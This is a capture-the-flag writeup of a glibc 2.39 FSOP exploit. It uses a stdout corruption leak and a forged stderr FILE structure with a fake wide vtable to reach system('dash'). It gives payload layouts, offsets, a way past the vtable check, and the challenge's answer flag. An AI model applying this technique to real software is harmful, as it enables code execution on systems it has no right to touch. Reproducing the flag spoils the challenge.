# The Emptiness Machine — Writeup

**Challenge**: Pwn / FSOP  
**Architecture**: x86-64 ELF  
**Libc**: Ubuntu glibc 2.39 (`2.39-0ubuntu8.7`)  
**Protections**: PIE, Full RELRO, NX, no canary, IBT and SHSTK properties  
**Flag**: `HTB{f4ll1ng_4_th3_pr0m1s3_0f_th3_3mptin355_m4ch1ne :)_ec48bb29f4d0691deabcdcc259f8743b}`

---

## Overview

The binary has no conventional stack buffer and almost no application logic.
Instead, it deliberately passes libc's `stdout` and `stderr` objects to two
bounded `%s` conversions:

```c
scanf("%40s", stdout);
printf(second_prompt);
scanf("%224s", stderr);
```

The first write corrupts enough of `stdout` to turn the following `printf` into
a libc disclosure. The second write replaces the complete 224-byte
`_IO_2_1_stderr_` object, including its primary vtable pointer.

The final exploit chain is:

```text
stdout corruption
    -> leak _IO_wfile_jumps
    -> recover libc base
    -> replace stderr _IO_FILE_plus
    -> pass glibc vtable validation with _IO_wfile_jumps
    -> exit-time _IO_flush_all
    -> _IO_wfile_overflow
    -> _IO_wdoallocbuf
    -> fake wide-vtable __doallocate
    -> system("dash")
```

## Triage

The target is a small, unstripped PIE:

```text
ELF 64-bit LSB pie executable, x86-64
Interpreter: ./glibc/ld-linux-x86-64.so.2
```

The relevant mitigations are:

| Mitigation | State | Consequence |
|------------|-------|-------------|
| PIE | Enabled | Binary and libc addresses are randomized |
| Full RELRO | Enabled | GOT overwrite is unavailable |
| NX | Enabled | Injected data is not executable |
| Canary | Absent | Not relevant because there is no stack overflow |
| IBT / SHSTK | Advertised | Avoided by using legitimate libc call paths |

The challenge ships with Ubuntu glibc 2.39. Modern glibc no longer provides the
old malloc/free-hook route and validates primary FILE vtable pointers.

## Ghidra Analysis

GhidraMCP loaded the binary at image base `0x100000` and decompiled `main` at
`0x1011a9`:

```c
void main(void)
{
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
    puts(banner);
    printf(first_prompt);
    __isoc99_scanf(format_40s, stdout);
    printf(second_prompt);
    __isoc99_scanf("%224s", stderr);
}
```

The underlying PIE-relative addresses are:

| Item | Address |
|------|---------|
| `main` | `0x11a9` |
| First format string | `0x273d` |
| Second format string | `0x2825` |
| First scanf call | `0x1215` |
| Second scanf call | `0x1247` |

Ghidra XREFs independently confirmed both format strings and destinations.

The supplied libc exports:

```text
system             0x058750
_IO_wfile_overflow 0x08ce20
_IO_file_jumps     0x202030
_IO_wfile_jumps    0x202228
_IO_2_1_stderr_    0x2044e0
_IO_2_1_stdout_    0x2045c0
```

Both standard stream objects are exactly `0xe0` bytes.

## Stage 1: Corrupting Stdout

The first scanf accepts at most 40 non-whitespace bytes. The working payload is
33 bytes:

```python
payload = (
    p32(0xFBAD1800) +
    p32(0) +
    p64(0) * 3 +
    b"\x00"
)
```

This changes:

- `_flags` to `0xfbad1800`;
- the three read pointers to zero;
- the low byte of `_IO_write_base`.

`scanf` appends another NUL immediately after the supplied bytes. When the
program executes the next `printf`, the corrupted write range causes stdout to
emit adjacent libc FILE state.

The disclosure contains a real `_IO_wfile_jumps` pointer. The solver searches
the returned bytes for a canonical pointer whose low page offset matches the
supplied symbol:

```python
base = leaked_pointer - libc.sym["_IO_wfile_jumps"]
```

This avoids depending on a fixed banner or leak length. The observed leak
position changed between local and remote executions, while the symbol-based
calculation remained stable.

## Stage 2: Replacing Stderr

The second conversion writes exactly 224 bytes:

```c
scanf("%224s", stderr);
```

That covers the complete `_IO_FILE_plus`, including the primary vtable pointer
at offset `0xd8`.

The exploit uses `stderr - 0x10` as a fake `_IO_wide_data` object. This makes
important wide-data fields alias controlled locations inside stderr:

| Wide-data field | Wide offset | Aliased stderr offset | Value |
|-----------------|-------------|-----------------------|-------|
| `_IO_write_base` | `0x18` | `0x08` | `0` |
| `_IO_write_ptr` | `0x20` | `0x10` | `1` |
| `_IO_buf_base` | `0x30` | `0x20` | `0` |
| Wide vtable | `0xe0` | `0xd0` | `stderr + 0x18` |

The main FILE fields are:

```text
stderr+0x88: lock pointer -> stderr+0x90
stderr+0xa0: wide_data    -> stderr-0x10
stderr+0xc0: mode         -> 1
stderr+0xd8: vtable       -> _IO_wfile_jumps
```

Using the real `_IO_wfile_jumps` as the primary vtable is critical: it lies in
glibc's permitted jump-table region and passes `_IO_vtable_check`.

## Exit-Flush Predicate

When `main` returns, libc processes the stream list through `_IO_flush_all`.
Because `_mode` is positive, it checks the wide write pointers:

```text
wide_data->_IO_write_ptr > wide_data->_IO_write_base
```

The aliases at stderr offsets `0x10` and `0x08` are set to `1` and `0`,
respectively, satisfying this condition.

`_IO_flush_all` then calls the overflow member from `_IO_wfile_jumps`, reaching
`_IO_wfile_overflow`.

## Fake Wide Vtable

`_IO_wfile_overflow` sees a NULL wide buffer base and calls
`_IO_wdoallocbuf`.

The supplied-libc disassembly shows the decisive instructions:

```text
mov rax, [wide_data + 0xe0]
call [rax + 0x68]
```

The fake wide vtable is placed at:

```text
stderr + 0x18
```

Its `+0x68` slot therefore aliases:

```text
stderr + 0x80
```

The solver places `system` at that offset:

```python
fake[0x80:0x88] = p64(system)
fake[0xD0:0xD8] = p64(stderr + 0x18)
fake[0xD8:0xE0] = p64(_IO_wfile_jumps)
```

The indirect call consequently becomes:

```c
system(stderr);
```

## Why the Command Is `dash`

The start of stderr is simultaneously:

- the `_flags` field used by libc; and
- the command string passed to `system`.

The first command attempt used `sh;`, but its leading byte is:

```text
's' = 0x73
```

Bit `0x2` is set in `0x73`. `_IO_wdoallocbuf` interprets this as
`_IO_UNBUFFERED` and bypasses the fake wide-vtable call.

The working command is:

```text
dash
```

Its first byte is:

```text
'd' = 0x64
```

`0x64` clears both relevant flags:

```text
0x64 & 0x2 == 0  # not _IO_UNBUFFERED
0x64 & 0x8 == 0  # writes permitted
```

The payload therefore begins:

```python
fake[0:5] = b"dash\x00"
```

`system(stderr)` launches a shell that continues reading from the existing
connection.

## `%s` Delimiter Constraint

Binary NUL bytes are accepted by the scanf conversion, but these bytes terminate
`%s` input:

```text
09 0a 0b 0c 0d 20
```

ASLR-derived libc pointers occasionally contain one of those whitespace bytes.
The solver checks all 224 payload bytes before sending:

```python
bad = [
    (offset, byte)
    for offset, byte in enumerate(payload)
    if byte in SCANF_WHITESPACE
]
```

If an unsafe layout is found, it closes the connection and retries with fresh
ASLR. Local verification observed this behavior before succeeding on the next
process.

## Verification

Local execution uses the exact supplied loader and libc:

```bash
source ~/reversing-env/bin/activate
python3 RE-Targets/the_emptiness_machine/artifacts/solver_01_stdout_leak_stderr_fsop.py
```

The spawned shell returned:

```text
EMPTINESS_MACHINE_PWNED
```

Remote execution:

```bash
source ~/reversing-env/bin/activate
python3 RE-Targets/the_emptiness_machine/artifacts/solver_01_stdout_leak_stderr_fsop.py REMOTE
```

Two independent connections returned:

```text
HTB{f4ll1ng_4_th3_pr0m1s3_0f_th3_3mptin355_m4ch1ne :)_ec48bb29f4d0691deabcdcc259f8743b}
```

## Solver

The complete verified exploit is:

```text
artifacts/solver_01_stdout_leak_stderr_fsop.py
```

Solver SHA256:

```text
7abc51fe79995e6572b7512eb10cee6f32250a1779e0380586a6c199202749cf
```

The original challenge binary and supplied libc were never modified.
